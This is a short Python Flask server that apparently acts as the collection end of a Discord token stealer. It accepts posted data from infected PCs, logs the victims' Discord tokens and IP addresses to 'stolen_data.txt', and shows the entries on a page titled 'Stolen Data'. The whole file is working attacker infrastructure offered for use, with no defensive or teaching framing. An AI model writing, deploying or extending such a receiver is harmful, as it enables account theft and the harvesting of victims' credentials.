from flask import Flask, request, jsonify
import json
from datetime import datetime
import os

app = Flask(__name__)

# File to store received data
LOG_FILE = "stolen_data.txt"

@app.route('/', methods=['GET'])
def home():
    return "Webhook receiver is running!", 200

@app.route('/incoming', methods=['POST', 'GET'])
def receive():
    if request.method == 'GET':
        return "Send POST requests here", 200
    
    try:
        # Get the data
        data = request.get_json()
        if not data:
            data = {"raw": request.get_data(as_text=True)}
        
        # Add timestamp
        data['timestamp'] = datetime.now().isoformat()
        data['ip'] = request.remote_addr
        
        # Save to file
        with open(LOG_FILE, 'a') as f:
            f.write(json.dumps(data) + "\n")
        
        # Also print to console (Render will show this in logs)
        print(f"[!] Received data from {data.get('pc', 'unknown')}")
        print(f"[!] Discord tokens found: {len(data.get('discord_tokens', []))}")
        
        return jsonify({"status": "ok", "received": True}), 200
        
    except Exception as e:
        print(f"Error: {e}")
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/view', methods=['GET'])
def view_data():
    """View received data"""
    if not os.path.exists(LOG_FILE):
        return "No data received yet", 200
    
    with open(LOG_FILE, 'r') as f:
        lines = f.readlines()
    
    result = "<h1>Stolen Data</h1><pre>"
    for line in lines[-20:]:  # Show last 20 entries
        result += line + "\n\n"
    result += "</pre>"
    return result

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)
